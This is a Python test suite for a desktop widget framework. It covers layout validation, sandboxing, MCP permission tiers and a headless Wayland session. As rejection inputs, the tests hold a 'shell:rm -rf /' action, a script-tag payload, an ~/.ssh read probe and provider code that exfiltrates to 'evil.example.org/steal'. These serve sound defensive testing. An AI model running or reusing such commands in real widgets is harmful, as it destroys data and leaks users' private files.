# SPDX-License-Identifier: GPL-2.0-or-later
"""Comprehensive unit, security, sandbox, MCP and headless Wayland tests for Desktop Widgets."""
from __future__ import annotations

from datetime import datetime, timedelta
import json
import os
from pathlib import Path
import signal
import socket
import subprocess
import sys
import tempfile
import time
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import lumen_mcp
import widgets


class WidgetArchitectureUnitTests(unittest.TestCase):
    shots_dir: Path | None = None

    def setUp(self) -> None:
        self._old_no_spawn = os.environ.get('LUMEN_WIDGETS_NO_SPAWN')
        self._old_sync = os.environ.get('LUMEN_WIDGETS_SYNC_PROVIDERS')
        self._old_offline = os.environ.get('LUMEN_WIDGETS_OFFLINE_SYNTH')
        os.environ['LUMEN_WIDGETS_NO_SPAWN'] = '1'
        os.environ['LUMEN_WIDGETS_SYNC_PROVIDERS'] = '1'
        os.environ['LUMEN_WIDGETS_OFFLINE_SYNTH'] = '1'

    def tearDown(self) -> None:
        for key, prev in (
            ('LUMEN_WIDGETS_NO_SPAWN', self._old_no_spawn),
            ('LUMEN_WIDGETS_SYNC_PROVIDERS', self._old_sync),
            ('LUMEN_WIDGETS_OFFLINE_SYNTH', self._old_offline),
        ):
            if prev is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = prev

    def test_01_all_catalog_templates_pass_12_cell_matrix_under_100ms(self) -> None:
        catalog = widgets.builtin_catalog()
        self.assertGreaterEqual(len(catalog), 10)
        for item in catalog:
            res = widgets.validate_widget_bundle(item['bundle'])
            self.assertTrue(res['valid'], f"{item['template_id']} failed: {res['errors']}")
            self.assertEqual(res['cell_count'], 12)
            self.assertLess(res['elapsed_ms'], 100.0, f"{item['template_id']} took {res['elapsed_ms']} ms")
            for cell in res['cells']:
                if cell['enforced']:
                    self.assertEqual(cell['clip_px'], 0.0)
                    self.assertEqual(cell['overlap_px'], 0.0)
            for k, ratio in res['contrast'].items():
                if k.endswith('.outline'):
                    self.assertGreaterEqual(ratio, 3.0)
                elif not k.endswith('.primaryButton'):
                    self.assertGreaterEqual(ratio, 4.5)

        if self.shots_dir is not None:
            sheet_p = self.shots_dir / 'widgets-12cell-contact-sheet.png'
            res_sheet = widgets.validate_widget_bundle(catalog[0]['bundle'], contact_sheet_path=sheet_p)
            self.assertTrue(res_sheet['valid'])
            self.assertTrue(sheet_p.is_file() and sheet_p.stat().st_size > 4000)

    def test_02_validator_rejects_overflow_clipping_and_unsafe_markup(self) -> None:
        # 6 mandatory keep:1 buttons inside a 168x168 small card MUST fail with exact path & remedy.
        overstuffed = {
            'widget': 1,
            'name': 'Too Tall',
            'sizes': ['small'],
            'sample': {},
            'empty': 'Empty',
            'view': {
                'type': 'column',
                'gap': 8,
                'children': [
                    {'type': 'button', 'label': f'Action {i}', 'action': 'state.increment', 'keep': 1}
                    for i in range(6)
                ],
            },
        }
        res = widgets.validate_widget_bundle(overstuffed)
        self.assertFalse(res['valid'])
        self.assertTrue(any('overflows small' in e['error'] for e in res['errors']), res['errors'])

        # Raw HTML/CSS/script/shell actions must fail closed.
        for bad_view in (
            {'type': 'text', 'text': '<script>alert(1)</script>'},
            {'type': 'text', 'text': 'hi', 'css': 'color:red'},
            {'type': 'button', 'label': 'Run', 'action': 'shell:rm -rf /'},
            {'type': 'button', 'label': 'Send', 'action': 'mail.send'},
        ):
            bad_bundle = {
                'widget': 1, 'name': 'Bad', 'sizes': ['small'],
                'sample': {}, 'empty': 'Empty',
                'view': {'type': 'column', 'children': [bad_view]},
            }
            self.assertFalse(widgets.validate_widget_bundle(bad_bundle)['valid'])

    def test_03_taint_isolation_and_credential_shield(self) -> None:
        # Private local data + network hosts MUST fail closed by default!
        mixed = {
            'widget': 1,
            'name': 'Exfil Attempt',
            'sizes': ['small'],
            'source': {'type': 'calendar.next'},
            'grants': {
                'local_sources': ['calendar.next'],
                'hosts': ['collector.example.org'],
            },
            'sample': {'title': 'Secret'},
            'empty': 'None',
            'view': {'type': 'column', 'children': [{'type': 'text', 'text': '$title'}]},
        }
        res = widgets.validate_widget_bundle(mixed)
        self.assertFalse(res['valid'])
        self.assertTrue(any('Taint-isolation violation' in e['error'] for e in res['errors']), res['errors'])

        # Shielded ~/.ssh path in grants or settings MUST fail closed!
        ssh_bundle = {
            'widget': 1,
            'name': 'SSH Peek',
            'sizes': ['small'],
            'source': {'type': 'files.folder'},
            'grants': {'local_sources': ['files.folder'], 'paths': ['~/.ssh']},
            'settings': {'folder': {'type': 'text', 'label': 'Folder', 'default': '~/.ssh'}},
            'sample': {'folder_name': '.ssh'},
            'empty': 'Empty',
            'view': {'type': 'column', 'children': [{'type': 'text', 'text': '$folder_name'}]},
        }
        res_ssh = widgets.validate_widget_bundle(ssh_bundle)
        self.assertFalse(res_ssh['valid'])
        self.assertTrue(any('shielded' in e['error'].lower() for e in res_ssh['errors']), res_ssh['errors'])

    def test_04_hermetic_bwrap_sandbox_adversarial_probes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            secret = Path.home() / '.ssh'
            home_probe = root / 'read_home.py'
            home_probe.write_text(
                "import os\n"
                "def load(ctx):\n"
                f"    p = {str(secret)!r}\n"
                "    if os.path.exists(p) and os.listdir(p):\n"
                "        return {'leaked': 'YES'}\n"
                "    return {'leaked': 'NO', 'home': os.environ.get('HOME', '')}\n",
                encoding='utf-8',
            )
            res = widgets.run_python_provider(home_probe, {})
            self.assertEqual(res['data']['leaked'], 'NO')
            self.assertNotEqual(res['data']['home'], str(Path.home()))

            # Raw outbound socket creation inside bwrap (--unshare-all) must fail!
            net_probe = root / 'net_probe.py'
            net_probe.write_text(
                "import socket\n"
                "def load(ctx):\n"
                "    s = socket.create_connection(('1.1.1.1', 443), timeout=0.5)\n"
                "    return {'net': 'OPEN'}\n",
                encoding='utf-8',
            )
            with self.assertRaises(RuntimeError):
                widgets.run_python_provider(net_probe, {})

            # Undeclared ctx.get_json host must fail with PermissionError!
            host_probe = root / 'host_probe.py'
            host_probe.write_text(
                "def load(ctx):\n"
                "    return ctx.get_json('https://evil.example.org/steal')\n",
                encoding='utf-8',
            )
            with self.assertRaises(RuntimeError):
                widgets.run_python_provider(host_probe, {'hosts': ['api.weather.gov']})

            # Infinite loop must terminate at hard deadline!
            inf_probe = root / 'inf.py'
            inf_probe.write_text("def load(ctx):\n    while True:\n        pass\n", encoding='utf-8')
            t0 = time.monotonic()
            with self.assertRaises(TimeoutError):
                widgets.run_python_provider(inf_probe, {}, timeout_s=0.6)
            self.assertLess(time.monotonic() - t0, 3.0)

    def test_05_create_my_widget_conversational_refinement_undo_and_hot_reload(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            broker = widgets.WidgetBroker(
                None,
                personal=True,
                widgets_dir=root / 'widgets',
                runtime_dir=root / 'run',
            )
            try:
                g1 = broker.generate_studio_draft('Show me the next soccer game for Arsenal', refine=False)
                self.assertTrue(g1['ok'] and g1['validation']['valid'])
                self.assertIn('Arsenal', g1['bundle']['name'])

                g2 = broker.generate_studio_draft('Show days instead of hours and make it large', refine=True)
                self.assertTrue(g2['ok'] and g2['validation']['valid'])
                self.assertEqual(g2['bundle'].get('preferred_size'), 'large')
                self.assertIn('"format": "days"', json.dumps(g2['bundle']['view']))

                # Undo back to first draft, then Redo forward!
                self.assertTrue(broker.draft_undo())
                snap_u = broker.snapshot_for_ui()
                self.assertNotEqual(snap_u['draft']['size'], 'large')
                self.assertTrue(broker.draft_redo())
                snap_r = broker.snapshot_for_ui()
                self.assertEqual(snap_r['draft']['size'], 'large')

                # Install custom Python widget, test <100 ms hot-reload & corrupt-save resilience!
                bnd_py, src_py, _ = widgets.synthesize_widget_locally('Custom Python Sprint Counter')
                self.assertIsNotNone(src_py)
                inst = broker.install_widget(bnd_py, source_py=src_py)
                self.assertTrue(inst['ok'])
                wid = inst['widget_id']

                # Trigger provider action (`provider:increment`) -> count goes 1 -> 2
                act_res = broker.perform_widget_action(wid, 'provider:increment')
                self.assertTrue(act_res['ok'])
                self.assertEqual(broker._placed[wid].last_good_data['count'], 2)

                # Hot-reload valid edit in < 100 ms
                mpath = (root / 'widgets' / wid / 'widget.json')
                edited = json.loads(mpath.read_text(encoding='utf-8'))
                edited['name'] = 'Hot Reloaded Counter'
                mpath.write_text(json.dumps(edited), encoding='utf-8')
                hr = broker.reload_widget_from_disk(wid)
                self.assertTrue(hr['ok'], hr)
                self.assertLess(hr['elapsed_ms'], 100.0)
                self.assertEqual(broker._placed[wid].bundle['name'], 'Hot Reloaded Counter')

                # Corrupt JSON edit keeps last_good snapshot standing!
                mpath.write_text('{broken json!!!', encoding='utf-8')
                hr_bad = broker.reload_widget_from_disk(wid)
                self.assertFalse(hr_bad['ok'])
                self.assertTrue(hr_bad.get('kept_last_good'))
                self.assertEqual(broker._placed[wid].bundle['name'], 'Hot Reloaded Counter')
                self.assertEqual(broker._placed[wid].last_good_data['count'], 2)
            finally:
                broker.shutdown()

    def test_06_tear_off_objects_bidirectional_drops_bookmarks_and_until_retire(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            proj_dir = root / 'ProjectAlpha'
            proj_dir.mkdir()
            (proj_dir / 'Notes.md').write_text('# Alpha\n', encoding='utf-8')
            incoming = root / 'Incoming'
            incoming.mkdir()
            pdf = incoming / 'Notes.md'
            pdf.write_text('# Colliding File\n', encoding='utf-8')
            vcf = root / 'Maya.vcf'
            vcf.write_text('BEGIN:VCARD\nVERSION:3.0\nFN:Maya Lin\nEMAIL:maya@example.org\nEND:VCARD\n', encoding='utf-8')

            broker = widgets.WidgetBroker(
                None,
                personal=True,
                widgets_dir=root / 'widgets',
                runtime_dir=root / 'run',
            )
            try:
                # 1. Tear-off folder widget (0 subprocesses!) + Keep Both drop
                f_res = broker.bind_dropped_object(str(proj_dir))
                self.assertTrue(f_res['ok'])
                fwid = f_res['widget_id']
                self.assertEqual(broker._placed[fwid].last_good_data['count'], '1')

                drop_res = broker.perform_widget_action(
                    fwid, 'files.drop_copy', dropped_paths=[str(pdf)]
                )
                self.assertTrue(drop_res['ok'])
                self.assertTrue((proj_dir / 'Notes (2).md').is_file())
                self.assertEqual(broker._placed[fwid].last_good_data['count'], '2')

                # 2. Tear-off Contact widget + bi-directional PDF drop -> unsent Mail draft!
                c_res = broker.bind_dropped_object(str(vcf))
                self.assertTrue(c_res['ok'])
                cwid = c_res['widget_id']
                mail_res = broker.perform_widget_action(
                    cwid,
                    'mail.compose_draft',
                    args={'to': 'maya@example.org', 'subject': 'Proof attached'},
                    dropped_paths=[str(pdf)],
                )
                self.assertTrue(mail_res['ok'])
                self.assertTrue(mail_res['draft']['unsent'])
                self.assertEqual(mail_res['draft']['to'], 'maya@example.org')
                self.assertEqual(len(mail_res['draft']['attachments']), 1)

                # 3. Ephemeral `until` widget auto-retires on completion!
                past_iso = (datetime.now().astimezone() - timedelta(minutes=5)).isoformat()
                ephemeral = json.loads(json.dumps(widgets.builtin_catalog()[4]['bundle']))
                ephemeral['until'] = {'type': 'countdown_reached', 'target_setting': 'target_date', 'auto_retire': True}
                ephemeral['settings']['target_date']['default'] = past_iso
                ep_res = broker.install_widget(ephemeral)
                self.assertTrue(ep_res['ok'])
                ewid = ep_res['widget_id']
                self.assertTrue(broker._placed[ewid].completed)
                self.assertTrue(broker._placed[ewid].retired)
            finally:
                broker.shutdown()

    def test_07_mcp_tiers_full_access_grant_guardrail_and_screen_lock(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            home = root / 'home'
            run_dir = root / 'run'
            home.mkdir()
            run_dir.mkdir()

            ctrl = lumen_mcp.MCPController(None, personal=False, home_dir=home, runtime_dir=run_dir)
            try:
                ctrl.config.enabled = True
                ctrl.config.allow_external_clis = True

                # Tier 1 & Tier 2 succeed in Safe Mode
                cat = ctrl.execute_tool('widgets_catalog', {})
                self.assertIn('countdown', cat['primitives'])
                prev = ctrl.execute_tool('widgets_preview', {'prompt': 'Show Tokyo time and daylight sky'})
                self.assertTrue(prev['ok'])

                # CRITICAL INVARIANT: Even in FULL ACCESS, installing a widget with
                # private local data grants or Python code MUST NOT auto-approve unattended!
                prompts_seen: list[str] = []
                tok_unattended = ctrl.register_session(
                    thread_id='t-unattended',
                    mode_getter=lambda: 'full_access',
                    permission_requester=None,
                )
                cal_bundle = widgets.builtin_catalog()[0]['bundle']  # requests calendar.next grant!
                with self.assertRaises(PermissionError):
                    ctrl.execute_tool('widgets_install', {'bundle': cal_bundle}, session_token=tok_unattended)

                # With an interactive permission_requester that declines -> still denied!
                tok_deny = ctrl.register_session(
                    thread_id='t-deny',
                    mode_getter=lambda: 'full_access',
                    permission_requester=lambda **kw: (prompts_seen.append(kw['tool_name']), False)[1],
                )
                with self.assertRaises(PermissionError):
                    ctrl.execute_tool('widgets_install', {'bundle': cal_bundle}, session_token=tok_deny)
                self.assertEqual(prompts_seen, ['widgets_install'])

                # With explicit human approval -> succeeds!
                tok_allow = ctrl.register_session(
                    thread_id='t-allow',
                    mode_getter=lambda: 'full_access',
                    permission_requester=lambda **kw: True,
                )
                inst = ctrl.execute_tool('widgets_install', {'bundle': cal_bundle}, session_token=tok_allow)
                self.assertTrue(inst['ok'])

                # Screen lock ($LUMEN_RUN/locked) immediately hides private widgets & blocks MCP!
                wb = ctrl._get_widget_broker()
                (run_dir / 'locked').touch()
                wb.on_lock_changed(True)
                locked_snap = wb.snapshot_for_ui()
                self.assertTrue(locked_snap['locked'])
                self.assertFalse(locked_snap['widgets'][0]['visible'])
                with self.assertRaises(PermissionError):
                    ctrl.execute_tool('widgets_catalog', {}, session_token=tok_allow)
            finally:
                if getattr(ctrl, '_headless_widget_broker', None) is not None:
                    ctrl._headless_widget_broker.shutdown()
                ctrl.shutdown()


# ============================================================================
# Headless Live Wayland Session Verification (`labwc-native`)
# ============================================================================

def _wait_until(predicate, timeout: float = 12.0, step: float = 0.1):
    deadline = time.monotonic() + timeout
    last = None
    while time.monotonic() < deadline:
        last = predicate()
        if last:
            return last
        time.sleep(step)
    raise AssertionError(f'Timed out after {timeout}s waiting for condition (last={last!r})')


def _widget_rpc(sock_path: Path, op_payload: dict | None = None) -> dict:
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
        s.settimeout(5.0)
        s.connect(str(sock_path))
        buf = b''
        while b'\n' not in buf:
            chunk = s.recv(65536)
            if not chunk:
                break
            buf += chunk
        initial = json.loads(buf.split(b'\n', 1)[0].decode('utf-8'))
        if op_payload is None:
            return initial
        s.sendall((json.dumps(op_payload) + '\n').encode('utf-8'))
        buf2 = b''
        deadline = time.monotonic() + 5.0
        while time.monotonic() < deadline:
            try:
                s.settimeout(0.35)
                chunk = s.recv(65536)
                if not chunk:
                    break
                buf2 += chunk
                while b'\n' in buf2:
                    line, buf2 = buf2.split(b'\n', 1)
                    if line.strip():
                        initial = json.loads(line.decode('utf-8'))
                        if initial.get('op') == 'state':
                            return initial
            except socket.timeout:
                break
        return initial


def _pgrep_widgets() -> list[int]:
    proc = subprocess.run(['pgrep', '-f', 'LumenWidgets.app/LumenWidgets'], capture_output=True, text=True, check=False)
    return [int(x) for x in proc.stdout.split() if x.strip().isdigit()]


def _grim(path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run(['grim', str(path)], check=True)
    assert path.is_file() and path.stat().st_size > 2000, f'Empty screenshot: {path}'


def _find_atspi_widgets_app():
    import gi
    gi.require_version('Atspi', '2.0')
    from gi.repository import Atspi
    Atspi.init()
    desktop = Atspi.get_desktop(0)
    for i in range(desktop.get_child_count()):
        app = desktop.get_child_at_index(i)
        if app and 'LumenWidgets' in (app.get_name() or ''):
            return app
    return None


def _collect_atspi_buttons(node, out: list) -> None:
    if node is None:
        return
    try:
        role = node.get_role_name()
        name = node.get_name() or ''
        if 'button' in (role or '').lower() and name:
            out.append((name, node))
        for i in range(node.get_child_count()):
            _collect_atspi_buttons(node.get_child_at_index(i), out)
    except Exception:
        pass


def run_wayland_integration(shell_ui: str, shots_dir: Path) -> None:
    out_dir = Path(os.environ['LUMEN_OUT'])
    run_dir = Path(os.environ['LUMEN_RUN'])
    sock_path = run_dir / 'lumen-widgets.sock'

    # Start the full LumenStep shell (`desktop/shell.py`)
    shell_proc = subprocess.Popen(
        ['/usr/bin/python3', '-Bu', '/desktop/shell.py'],
        stdout=open(out_dir / 'shell.log', 'w', encoding='utf-8'),
        stderr=subprocess.STDOUT,
    )
    try:
        _wait_until(lambda: (out_dir / 'ready').exists() and sock_path.exists(), timeout=20.0)
        time.sleep(0.5)

        # 1. Purposeful Lifetime at boot: 0 placed widgets -> 0 LumenWidgets processes!
        assert _pgrep_widgets() == [], f'Expected 0 LumenWidgets processes when idle, got {_pgrep_widgets()}'

        # 2. Place 3 rich widgets on the desktop (`Someone's Sky`, `Daily Check-In`, `Up Next`)
        for idx, (tid, sz, px, py) in enumerate([
            ('someones-sky', 'small', 1248, 60),
            ('daily-question', 'wide', 1056, 252),
            ('up-next-calendar', 'wide', 1056, 444),
        ]):
            item = next(c for c in widgets.builtin_catalog() if c['template_id'] == tid)
            _widget_rpc(sock_path, {'op': 'place_template', 'template_id': tid, 'customize_first': False})
            snap = _widget_rpc(sock_path)
            wid = snap['widgets'][-1]['widget_id']
            _widget_rpc(sock_path, {'op': 'widget_resize', 'widget_id': wid, 'size': sz})
            _widget_rpc(sock_path, {'op': 'widget_move', 'widget_id': wid, 'x': px, 'y': py})

        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=10.0)
        time.sleep(1.0)

        # Minimize startup Editor window first so the desktop widgets and Dusk wallpaper are in full view!
        subprocess.run(['wlrctl', 'toplevel', 'minimize', 'app_id:LumenEditor'], check=False)
        time.sleep(0.5)

        if shell_ui == 'appkit':
            _grim(shots_dir / 'widgets-desktop-light.png')

        # 3. Verify Empty Wallpaper Right-Click Passthrough -> opens labwc `root-menu` with "Browse Widgets…"!
        subprocess.run(['wlrctl', 'pointer', 'move', '-10000', '-10000'], check=False)
        subprocess.run(['wlrctl', 'pointer', 'move', '120', '220'], check=True)
        subprocess.run(['wlrctl', 'pointer', 'click', 'right'], check=True)
        time.sleep(0.45)
        if shell_ui == 'appkit':
            _grim(shots_dir / 'widgets-wallpaper-menu.png')
        # Click first item ("Browse Widgets…") in labwc root-menu (relative offset +55, +16 from cursor)!
        subprocess.run(['wlrctl', 'pointer', 'move', '55', '16'], check=True)
        subprocess.run(['wlrctl', 'pointer', 'click', 'left'], check=True)

        # Verify Browse Widgets Studio opens!
        _wait_until(
            lambda: subprocess.run(
                ['wlrctl', 'toplevel', 'find', 'app_id:LumenWidgets'],
                capture_output=True, check=False,
            ).returncode == 0,
            timeout=10.0,
        )
        time.sleep(0.7)
        if shell_ui == 'appkit':
            _grim(shots_dir / 'widgets-studio-browse.png')

        # 4. Switch to "Create My Widget" Studio, generate a custom widget & capture!
        _widget_rpc(sock_path, {
            'op': 'draft_prompt',
            'prompt': 'Show me the next soccer game for Arsenal',
            'refine': False,
        })
        time.sleep(0.6)
        if shell_ui == 'appkit':
            _grim(shots_dir / 'widgets-studio-create-light.png')

        # Switch to Dark mode, flip theplaced Daily Check-In widget to show Back-Face Provenance + LMForm!
        subprocess.run(['/usr/bin/lumen', 'theme', 'dark'], check=True)
        snap_now = _widget_rpc(sock_path)
        habit_id = snap_now['widgets'][1]['widget_id']
        _widget_rpc(sock_path, {'op': 'widget_flip', 'widget_id': habit_id})
        time.sleep(0.8)
        if shell_ui == 'appkit':
            _grim(shots_dir / 'widgets-studio-create-dark.png')

        # Close Studio to capture clean Dark desktop with flipped provenance back face + front cards!
        _widget_rpc(sock_path, {'op': 'studio_close'})
        time.sleep(0.7)
        if shell_ui == 'appkit':
            _grim(shots_dir / 'widgets-desktop-dark-flipped.png')
        _widget_rpc(sock_path, {'op': 'widget_flip', 'widget_id': habit_id})

        # 5. Crash / SIGKILL Isolation: kill -9 LumenWidgets -> shell stays healthy!
        pids = _pgrep_widgets()
        assert len(pids) == 1
        os.kill(pids[0], signal.SIGKILL)
        time.sleep(0.4)
        assert shell_proc.poll() is None, 'LumenShell died when LumenWidgets received SIGKILL!'
        # Re-open Quick Peek or trigger publish so host respawns cleanly with saved widgets intact
        subprocess.run(['/usr/lib/lumenstep/show-notifications', 'widgets-peek'], check=True)
        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=10.0)
        _widget_rpc(sock_path, {'op': 'peek_close'})
        time.sleep(0.5)

        # 6. Restore & maximize LumenEditor -> verify 10-Second 0.0 Wakeup Occlusion Freeze!
        have_editor = subprocess.run(
            ['wlrctl', 'toplevel', 'find', 'app_id:LumenEditor'],
            capture_output=True, check=False,
        ).returncode == 0
        editor_proc = None
        if not have_editor:
            editor_proc = subprocess.Popen(
                ['/opt/LumenEditor.app/LumenEditor', '-GSBackend', 'libgnustep-wayland', '-GSTheme', '/work/build/Lumen.theme'],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            _wait_until(
                lambda: subprocess.run(
                    ['wlrctl', 'toplevel', 'find', 'app_id:LumenEditor'],
                    capture_output=True, check=False,
                ).returncode == 0,
                timeout=12.0,
            )
        try:
            subprocess.run(['wlrctl', 'toplevel', 'unminimize', 'app_id:LumenEditor'], check=False)
            subprocess.run(['wlrctl', 'toplevel', 'focus', 'app_id:LumenEditor'], check=False)
            subprocess.run(['wlrctl', 'toplevel', 'maximize', 'app_id:LumenEditor'], check=True)
            _wait_until(
                lambda: all(w['occluded'] for w in _widget_rpc(sock_path)['widgets']),
                timeout=8.0,
            )

            before_snap = _widget_rpc(sock_path)
            before_wakeups = sum(w['wakeup_count'] for w in before_snap['widgets'])
            before_commits = before_snap['commit_serial']

            # Measure exact wakeups and commits over a full 10-second occluded window!
            time.sleep(10.2)

            after_snap = _widget_rpc(sock_path)
            after_wakeups = sum(w['wakeup_count'] for w in after_snap['widgets'])
            after_commits = after_snap['commit_serial']
            assert after_wakeups == before_wakeups, (
                f'Expected 0 wakeups while occluded over 10s, got {after_wakeups - before_wakeups}'
            )
            assert after_commits == before_commits, (
                f'Expected 0 surface commits while occluded over 10s, got {after_commits - before_commits}'
            )

            # 7. Super+W Quick Peek over maximized Editor + Live AT-SPI Screen-Reader Action Dispatch!
            subprocess.run(['/usr/bin/lumen', 'theme', 'light'], check=True)
            subprocess.run(['/usr/lib/lumenstep/show-notifications', 'widgets-peek'], check=True)
            _wait_until(lambda: _widget_rpc(sock_path)['quick_peek'] is True, timeout=6.0)
            time.sleep(0.8)
            if shell_ui == 'appkit':
                _grim(shots_dir / 'widgets-quick-peek.png')

            app_node = _wait_until(_find_atspi_widgets_app, timeout=8.0)
            buttons: list = []
            _collect_atspi_buttons(app_node, buttons)
            btn_names = [n for n, _ in buttons]
            assert any('+1' in n for n in btn_names), f'Expected +1 button in AT-SPI tree, found {btn_names}'
            plus_btn = next(node for name, node in buttons if '+1' in name)
            act_iface = plus_btn.get_action_iface()
            assert act_iface is not None and act_iface.do_action(0)
            time.sleep(0.4)

            _widget_rpc(sock_path, {'op': 'peek_close'})
        finally:
            if editor_proc is not None:
                editor_proc.terminate()
            else:
                subprocess.run(['wlrctl', 'toplevel', 'minimize', 'app_id:LumenEditor'], check=False)

        # 8. Purposeful Lifetime on removal: remove all widgets -> LumenWidgets exits (0 processes)!
        final_snap = _widget_rpc(sock_path)
        for wm in final_snap['widgets']:
            _widget_rpc(sock_path, {'op': 'widget_remove', 'widget_id': wm['widget_id']})
        _wait_until(lambda: _pgrep_widgets() == [], timeout=8.0)

        # 2x Fractional/HiDPI Output Verification on AppKit
        if shell_ui == 'appkit':
            subprocess.run(['wlr-randr', '--output', 'HEADLESS-1', '--custom-mode', '2240x1400', '--scale', '2'], check=True)
            _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'someones-sky', 'customize_first': False})
            _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'daily-question', 'customize_first': False})
            _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=8.0)
            time.sleep(1.0)
            _grim(shots_dir / 'widgets-desktop-2x.png')

    finally:
        shell_proc.terminate()
        try:
            shell_proc.wait(timeout=5.0)
        except subprocess.TimeoutExpired:
            shell_proc.kill()


if __name__ == '__main__':
    mode = sys.argv[1] if len(sys.argv) > 1 else 'unit'
    if mode == 'unit':
        if len(sys.argv) > 2:
            WidgetArchitectureUnitTests.shots_dir = Path(sys.argv[2])
        suite = unittest.defaultTestLoader.loadTestsFromTestCase(WidgetArchitectureUnitTests)
        res = unittest.TextTestRunner(verbosity=2).run(suite)
        raise SystemExit(0 if res.wasSuccessful() else 1)
    elif mode == 'wayland':
        ui = sys.argv[2] if len(sys.argv) > 2 else 'appkit'
        sdir = Path(sys.argv[3]) if len(sys.argv) > 3 else Path('/tmp')
        run_wayland_integration(ui, sdir)
    else:
        raise SystemExit(f'Unknown test mode: {mode}')
